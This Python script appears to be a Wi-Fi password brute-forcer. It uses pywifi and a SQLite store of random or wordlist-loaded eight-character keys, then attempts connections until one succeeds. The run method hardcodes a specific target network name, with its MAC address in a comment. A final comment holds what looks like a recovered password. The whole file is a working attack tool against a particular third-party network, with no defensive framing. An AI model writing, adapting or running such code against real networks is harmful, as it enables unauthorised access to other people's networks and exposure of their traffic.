#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""
@File Name  : WiFi_passwd_break
@Author     : LeeCQ
@Date-Time  : 2020/2/12 11:07

"""

import random
import pywifi
from sqllib import SQLiteAPI
import logging
import sys
import types
import time

logger = logging.getLogger("logger")  # 创建实例
formatter = logging.Formatter("[%(asctime)s] < %(funcName)s: %(thread)d > [%(levelname)s] %(message)s")
# 终端日志
consle_handler = logging.StreamHandler(sys.stdout)
consle_handler.setFormatter(formatter)  # 日志文件的格式
logger.setLevel(logging.DEBUG)  # 设置日志文件等级
# logger.addHandler(consle_handler)  # 添加控制台

CHAR_LIST = 'qwertyuiopasdfghjklzxcvbnmQWERTYUIOPASDFGHJKLZXCVBNM1234567890'


class CreateDict:
    def __init__(self):
        self.db = SQLiteAPI('./support/wifiPasswd.db')
        self.create_tables()

    def create_tables(self):
        _c = "key char(8) unique, ok char(1)"
        self.db.create_table('passwd', _c)

    def input_key(self, l: list):
        """导入key到数据库"""

        return self.db.insert('passwd', ignore_repeat=True, key=l)

    def output_key(self, offset: int = 0, limit: int = 5000):
        """返回key"""

        return self.db.select('passwd', 'key', WHERE='ok is null', limit=limit, offset=offset)

    def update_key(self, key, ok):
        """更新key状态"""

        return self.db.update('passwd', where_key='key', where_value=key, ok=ok)

    def get_key(self, number, char_list: str or list = CHAR_LIST) -> str:
        """返回密码字符串

        :param char_list: 字符集
        :param number: 密码的位数
        :return: str
        """

        return ''.join(random.sample(char_list, number))

    def input_key_from_random_5000(self):
        keys = [self.get_key(8) for _ in range(5000)]
        _ = self.input_key(keys)
        logger.info(f'成功导入了{_}条数据')
        return _

    def input_key_from_file(self, file_name):
        all_line = 0
        with open(file_name, 'r') as f:
            while True:
                if keys := f.readlines(2000):
                    keys = [_.strip('\n') for _ in keys if len(_.strip('\n')) == 8]
                    all_line += self.input_key(keys)

                else:
                    break
        logger.info(f'从{file_name}导入了{all_line}条数据！')
        return all_line


class WifiBroken(CreateDict):
    """"""

    def __init__(self):
        super().__init__()
        self.card = pywifi.PyWiFi().interfaces()[0]

    def get_ssid_all(self):
        self.card.scan()
        return [_.ssid for _ in self.card.scan_results()]

    def yield_pws(self):
        offset = 0
        while True:
            res = self.output_key(offset)
            offset += 1
            if not res: break
            for _ in res:
                yield _[0]

    def wifi_connect(self, ssid, pw) -> bool:
        logger.info('Begin ... ')
        while True:
            if ssid in self.get_ssid_all():
                break
            else:
                print('\r', self.get_ssid_all(), end='', flush=True)
                time.sleep(1)
        profile = pywifi.Profile()
        profile.ssid = ssid
        profile.key = pw
        profile.auth = pywifi.const.AUTH_ALG_OPEN

        self.card.connect(self.card.add_network_profile(profile))  # 链接
        n = 0
        while self.card.status() == pywifi.const.IFACE_DISCONNECTED:
            print(f'\r当前状态：{self.card.status()}', end='')
            time.sleep(0.01)
            n += 1
            if n > 300:
                self.card.connect(self.card.add_network_profile(profile))  # 链接
                n = 0
        while self.card.status() == pywifi.const.IFACE_CONNECTING:
            print(self.card.status())
            time.sleep(0.1)
        if self.card.status() == pywifi.const.IFACE_CONNECTED:
            return True
        else:
            return False

    def run(self):
        for pw in self.yield_pws():
            if self.wifi_connect('CMCC-ey6F', pw):  # B0:30:55:D1:42:FE
                logger.info(f'登录成功：{pw}')
                self.update_key(pw, 1)
                return
            else:
                # print(f'登录失败:{pw}\r', end='')
                logger.debug(f'登录失败:{pw}, {self.card.status()}')
                self.update_key(pw, 0)
                time.sleep(0.1)


if __name__ == '__main__':
    a = WifiBroken().run()

# sWlhrbpN,
